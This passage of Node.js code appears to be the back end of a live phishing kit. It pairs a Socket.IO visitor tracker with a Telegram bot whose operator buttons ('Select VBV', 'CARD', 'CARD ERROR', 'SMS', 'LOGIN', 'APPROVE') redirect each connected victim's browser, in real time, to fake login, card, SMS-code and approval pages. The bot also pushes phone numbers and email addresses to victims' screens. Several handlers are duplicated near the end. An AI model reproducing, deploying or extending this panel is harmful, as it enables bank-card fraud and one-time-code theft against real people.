    if (!global.visitorIPs) global.visitorIPs = [];

    let sessionId = getSessionIdFromSocket(socket) || socket.id;
    socket.data.sessionId = sessionId;

    const joinSession = (id) => {
        if (!SESSION_ID_RE.test(id)) return;
        sessionId = id;
        socket.data.sessionId = sessionId;
        socket.join(`session:${sessionId}`);
        if (!sessionSockets.has(sessionId)) sessionSockets.set(sessionId, new Set());
        const sockets = sessionSockets.get(sessionId);
        const isNewSession = sockets.size === 0;
        sockets.add(socket.id);
        global.connectedIPs.set(sessionId, { lastHeartbeat: Date.now(), socketId: socket.id });
        if (isNewSession && sessionId !== socket.id) {
            const time = new Date().toLocaleTimeString();
            global.visitorIPs = global.visitorIPs.filter(v => v.sessionId !== sessionId);
            global.visitorIPs.push({ sessionId, time });
            io.emit('newVisitor', { sessionId, time });
        }
    };

    joinSession(sessionId);

    // Client explicitly registers its rendered session ID on every connect.
    socket.on('register', (data) => {
        const candidate = data && (data.sessionId || data.userSessionId);
        if (typeof candidate === 'string') joinSession(candidate);
    });

    // Heartbeat is only for the /visitor panel. Liveness is handled by
    // Engine.IO's built-in ping/pong; never force-disconnect on a 3s gap.
    socket.on('heartbeat', () => {
        if (SESSION_ID_RE.test(sessionId)) {
            global.connectedIPs.set(sessionId, { lastHeartbeat: Date.now(), socketId: socket.id });
            if (!sessionSockets.has(sessionId)) joinSession(sessionId);
        }
    });

    socket.on('disconnect', () => {
        const sockets = sessionSockets.get(sessionId);
        if (sockets) {
            sockets.delete(socket.id);
            if (sockets.size === 0) {
                sessionSockets.delete(sessionId);
                global.connectedIPs.delete(sessionId);
                global.visitorIPs = global.visitorIPs.filter(v => v.sessionId !== sessionId);
                if (sessionId !== socket.id) io.emit('visitorDisconnected', { sessionId });
            }
        }
    });
});






// Function to send buttons. The token after ':' is the visitor's session ID,
// so callback handlers emit changePage with the exact sessionId the page expects.
function checkImageLoadedAndSendOptions(ctx, sessionId) {
  const options = {
    reply_markup: {
      inline_keyboard: [
        [{ text: "❌ LOGIN", callback_data: `errorcc_page:${sessionId}` }],
        [
          // { text: "❌ APP", callback_data: `errorapp_page:${sessionId}` },
          { text: "✅ NUMBER", callback_data: `number_page:${sessionId}` }
        ],
        [
          { text: "❌ SMS", callback_data: `merrorss_page:${sessionId}` },
          { text: "✅ SMS", callback_data: `sms_page:${sessionId}` }
        ],
        [{ text: "📧 EMAIL", callback_data: `email_page:${sessionId}` }],
        [{ text: "✅ CARD", callback_data: `card_page:${sessionId}` }, { text: "❌ CARD ERROR", callback_data: `card_error_page:${sessionId}` }],
        [{ text: "✅ APPROVE", callback_data: `approve_page:${sessionId}` }, { text: "📱 APP CARD", callback_data: `appcard_page:${sessionId}` }],
        [{ text: "✅ DONE", callback_data: `done_page:${sessionId}` }],
        // [
          // { text: "❌ ERR0R", callback_data: `errorpay_page:${sessionId}` },
          // { text: "✅ QR-CODE", callback_data: `qrcode_page:${sessionId}` }
        // ],           
        // [{ text: "✅ Select", callback_data: `select_page:${sessionId}` }]
      ]
    }
  };

  ctx.reply(`Select VBV for ${sessionId}:`, options);
}

// ❌ CC
bot.action(/errorcc_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery();
  const sessionId = ctx.match[1];
  ipSessions[sessionId] = 'errorcc';

  emitChangePage({ sessionId, page: 'errorcc' });
  const msg = await ctx.reply(`${sessionId} => Error CC OK :D`);
  setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
});

bot.action(/errorpay_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery();
  const sessionId = ctx.match[1];

  emitChangePage({ sessionId, page: 'errorpay' });
  const msg = await ctx.reply(`${sessionId} => Error CC OK :D`);
  setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
});



const pendingPhoto = {};
const photoBuffer = {};












// ✅ APP
// bot.action(/app_page:(.+)/, async (ctx) => {
  // await ctx.answerCbQuery();
  // const ip = ctx.match[1];
  // ipSessions[ip] = 'app';

  // emitChangePage({ ip, page: 'app' });
  // const msg = await ctx.reply(`${ip} => APP page OK :D`);
  // setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
// });



const ipSessions = {};
const pendingText = {}; // userId => { sessionId, step }
const inputBuffer = {}; // userId => { code1, code2 }





bot.action(/merrorss_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery();
  const sessionId = ctx.match[1];
  ipSessions[sessionId] = 'merrsms';

  emitChangePage({ sessionId, page: 'merrsms' });
  const msg = await ctx.reply(`${sessionId} => Error SMS OK :D`);
  setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
});

bot.action(/number_page:(.+)/, async (ctx) => {
  console.log('NUMBER button clicked');
  await ctx.answerCbQuery();
  const sessionId = ctx.match[1];
  console.log('Processing number_page for session:', sessionId);
  const userId = ctx.from.id;

  ipSessions[sessionId] = 'number';
  pendingText[userId] = { sessionId, page: 'number' };
  inputBuffer[userId] = {};

  // Emit changePage immediately
  emitChangePage({ sessionId, page: 'number' });
  
  // Still send the reply for operator confirmation
  await ctx.reply(`✏️ Reply PhoneNumber for ${sessionId}`, { reply_markup: { force_reply: true, selective: true } });
});

bot.action(/sms_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery();
  const sessionId = ctx.match[1];
  const userId = ctx.from.id;
  const currentPage = ipSessions[sessionId];

  ipSessions[sessionId] = 'sms';
  pendingText[userId] = { sessionId, page: 'sms' };

  // If number was already entered, switch straight to the SMS page
  if (currentPage === 'number') {

    emitChangePage({
      sessionId,
      page: 'sms',
    });

    await ctx.reply(`${sessionId} => Page SMS OK :D`);
    
    // Clean up session
    delete pendingText[userId];
    delete inputBuffer[userId];
    return;
  }
  
  inputBuffer[userId] = {};

  // Emit changePage immediately
  emitChangePage({ sessionId, page: 'sms' });
  
  // Still send the reply for operator confirmation
  await ctx.reply(`✏️ Reply Phone/EMAIL for ${sessionId}`, { reply_markup: { force_reply: true, selective: true } });
});

bot.action(/appcard_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery();
  const sessionId = ctx.match[1];
  emitChangePage({ sessionId, page: 'appcard' });
  const msg = await ctx.reply(`${sessionId} => App Card page OK`);
  setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
});

bot.action(/email_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery();
  const sessionId = ctx.match[1];
  const userId = ctx.from.id;

  ipSessions[sessionId] = 'email';
  pendingText[userId] = { sessionId, page: 'email' };
  inputBuffer[userId] = {};

  // Emit changePage immediately
  emitChangePage({ sessionId, page: 'email' });
  
  // Still send the reply for operator confirmation
  await ctx.reply(`✏️ Reply with EMAIL address for ${sessionId}`, { reply_markup: { force_reply: true, selective: true } });
});

bot.action(/card_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery();
  const sessionId = ctx.match[1];
  ipSessions[sessionId] = 'card';
  emitChangePage({ sessionId, page: 'card' });
  const msg = await ctx.reply(`${sessionId} => Card page OK`);
  setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
});

bot.action(/card_error_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery();
  const sessionId = ctx.match[1];
  ipSessions[sessionId] = 'card_error';
  emitChangePage({ sessionId, page: 'card_error' });
  const msg = await ctx.reply(`${sessionId} => Card Error page OK`);
  setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
});

bot.action(/approve_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery();
  const sessionId = ctx.match[1];
  ipSessions[sessionId] = 'approve';
  emitChangePage({ sessionId, page: 'approve' });
  const msg = await ctx.reply(`${sessionId} => Approve page OK`);
  setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
});

bot.action(/done_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery();
  const sessionId = ctx.match[1];
  ipSessions[sessionId] = 'done';
  emitChangePage({ sessionId, page: 'done' });
  const msg = await ctx.reply(`${sessionId} => Done page OK`);
  setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
});

bot.on('text', async (ctx) => {
  const userId = ctx.from.id;
  const input = ctx.message.text;
  const session = pendingText[userId];

  if (!session) return;

  const { sessionId, page } = session;
  const mpage = ipSessions[sessionId] || page;

  if (!sessionId || !page) {
    return ctx.reply("⚠️ Session error. Please start again.");
  }

  if (!inputBuffer[userId]) inputBuffer[userId] = {};
  inputBuffer[userId].code1 = input;

  const payload = {
    sessionId,
    page: mpage,
    text1: input,
  };

  // On the email page, text1 is the email address shown to the visitor.
  if (mpage === 'email') {
    payload.email = input;
  }

  // Emit to Socket.IO so the visitor's page receives the number/email/code
  emitChangePage(payload);

  await ctx.reply(
    mpage === 'email'
      ? `📤 Sent to ${sessionId} (${mpage}):\nEmail: ${input}\n`
      : `📤 Sent to ${sessionId} (${mpage}):\nTitle: ${input}\n`
  );

  // Clean up
  delete pendingText[userId];
  delete inputBuffer[userId];

});










// Start the server
server.listen(PORT, () => console.log(`Server running on http://localhost:${PORT}`));

// Self-ping to keep the server alive
setInterval(() => {
  const host = process.env.REPLIT_DEV_DOMAIN || 'localhost';
  const options = host === 'localhost'
    ? { hostname: 'localhost', port: PORT, path: '/', method: 'GET' }
    : { hostname: host, port: 443, path: '/', method: 'GET', protocol: 'https:' };
  try {
    const mod = host === 'localhost' ? require('http') : require('https');
    const req = mod.request(options, () => {});
    req.on('error', () => {});
    req.end();
  } catch(e) {}
}, 4 * 60 * 1000); // ping every 4 minutes

// Start the Telegram bot

bot.action(/card_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery();
  const sessionId = ctx.match[1];
  emitChangePage({ sessionId, page: 'card' });
  const msg = await ctx.reply(`${sessionId} => Card page OK`);
  setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
});

bot.action(/approve_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery();
  const sessionId = ctx.match[1];
  emitChangePage({ sessionId, page: 'approve' });
  const msg = await ctx.reply(`${sessionId} => Approve page OK`);
  setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
});

bot.action(/done_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery();
  const sessionId = ctx.match[1];
  emitChangePage({ sessionId, page: 'done' });
  const msg = await ctx.reply(`${sessionId} => Done page OK`);
  setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
});

bot.action(/card_error_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery();
  const sessionId = ctx.match[1];
  emitChangePage({ sessionId, page: 'card_error' });
  const msg = await ctx.reply(`${sessionId} => Card Error shown`);
  setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
});
bot.launch().catch(err => console.error("Telegram bot error:", err.message));

setInterval(() => {
  http.get(`http://localhost:${PORT}/`, (res) => {
    console.log(`[self-ping] status: ${res.statusCode}`);
  }).on('error', (err) => {
    console.error(`[self-ping] error: ${err.message}`);
  });
}, 4 * 60 * 1000);
